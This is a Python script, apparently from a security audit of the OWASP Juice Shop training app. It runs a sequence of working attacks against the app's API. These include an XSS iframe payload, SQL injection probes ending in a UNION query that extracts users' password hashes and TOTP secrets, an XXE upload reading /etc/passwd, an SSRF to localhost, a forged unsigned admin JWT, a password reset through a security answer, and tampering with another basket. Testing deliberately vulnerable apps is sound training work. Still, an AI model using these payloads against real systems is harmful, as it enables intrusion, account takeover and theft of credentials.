import json
import time

import requests

from audit_lib import BASE, forge_jwt_none, jwt_parts

S = requests.Session()


def p(t, r, n=400):
    print(f"\n--- {t} -> {r.status_code} ({len(r.content)} o) final={r.url}")
    print("   ", r.text[:n].replace("\n", " "))


# 1. Feedback
S.headers["Authorization"] = "Bearer " + S.post(BASE + "/rest/user/login", json={
    "email": "auditeur.a.f13310@example.com", "password": "Passw0rd!2026"}).json()["authentication"]["token"]
uid = jwt_parts(S.headers["Authorization"].split()[1])["payload"]["data"]["id"]
print("uid A =", uid)
r = S.post(BASE + "/api/Feedbacks/", json={"UserId": uid, "comment": "Commentaire de test parfaitement banal", "rating": 3})
p("feedback banal", r)
r = S.post(BASE + "/api/Feedbacks/", json={"UserId": uid, "comment": "<iframe src=\"javascript:alert(`xss`)\"></iframe>", "rating": 1})
p("feedback xss", r)

# 2. Coupon
r = S.put(BASE + "/rest/basket/7/coupon/WMNSDY2019")
p("coupon WMNSDY2019", r, 200)

# 3. Reset password
r = S.post(BASE + "/rest/user/reset-password", json={"email": "auditeur.b.f13310@example.com", "answer": "bravo",
                                                     "new": "NewPass!2026", "repeat": "NewPass!2026"})
p("reset b", r, 200)

# 4. SQLi search
for q in ["apple", "apple'", "apple'--", "apple'))--", "apple' OR 1=1--", "apple')) OR 1=1--",
          "' )) UNION SELECT id,email,password,role,deluxeToken,lastLoginIp,profileImage,totpSecret,isActive FROM Users--",
          "')) UNION SELECT id,email,password,role,deluxeToken,lastLoginIp,profileImage,totpSecret,isActive FROM Users--"]:
    r = S.get(BASE + "/rest/products/search", params={"q": q})
    n = -1
    try:
        n = len(r.json().get("data", []))
    except Exception:
        pass
    print(f"\nq={q[:70]!r:75s} -> {r.status_code} n={n} body={r.text[:120].replace(chr(10), ' ')}")

# 5. file-upload
for path in ["/file-upload", "/api/Complaints/"]:
    xml = ('<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
           '<root>&xxe;</root>\n')
    r = S.post(BASE + path, files={"file": ("xxe.xml", xml.encode(), "text/xml")})
    p(f"upload {path}", r, 300)

# 6. SSRF
r = S.post(BASE + "/profile/image/url", json={"imageUrl": "http://127.0.0.1:4444/ssrf-preuve"}, allow_redirects=False)
p("ssrf no-redirect", r, 300)
print("   Location:", r.headers.get("Location"))

# 7. forged token
forged = forge_jwt_none({"data": {"id": 1, "email": "admin@juice-sh.op", "role": "admin"},
                         "iat": int(time.time()), "exp": int(time.time()) + 3600})
r = requests.get(BASE + "/profile", headers={"Authorization": "Bearer " + forged})
print("\n--- /profile forged ->", r.status_code, "| admin email in HTML:", "admin@juice-sh.op" in r.text,
      "| defaultAdmin:", "defaultAdmin" in r.text)
r = requests.get(BASE + "/rest/basket/1", headers={"Authorization": "Bearer " + forged})
p("basket 1 forged", r, 200)
r = requests.get(BASE + "/api/Users/", headers={"Authorization": "Bearer " + forged})
p("users forged", r, 120)
r = requests.get(BASE + "/rest/user/whoami", headers={"Authorization": "Bearer " + forged})
p("whoami forged", r, 200)
r = requests.get(BASE + "/profile", headers={"Authorization": "Bearer " + S.headers["Authorization"].split()[1]})
print("--- /profile real A ->", r.status_code, "| A email in HTML:", "auditeur.a" in r.text)

# 8. PUT basket item
r = S.put(BASE + "/api/BasketItems/10", json={"quantity": 99})
p("PUT item 10 (qty only)", r, 300)
r = S.put(BASE + "/api/BasketItems/10", json={"ProductId": 1, "BasketId": 8, "quantity": 99})
p("PUT item 10 (full)", r, 300)

# 9. TRACE
r = requests.request("TRACE", BASE + "/")
p("TRACE", r, 200)

# 10. complaints
r = S.get(BASE + "/api/Complaints/")
p("complaints", r, 600)
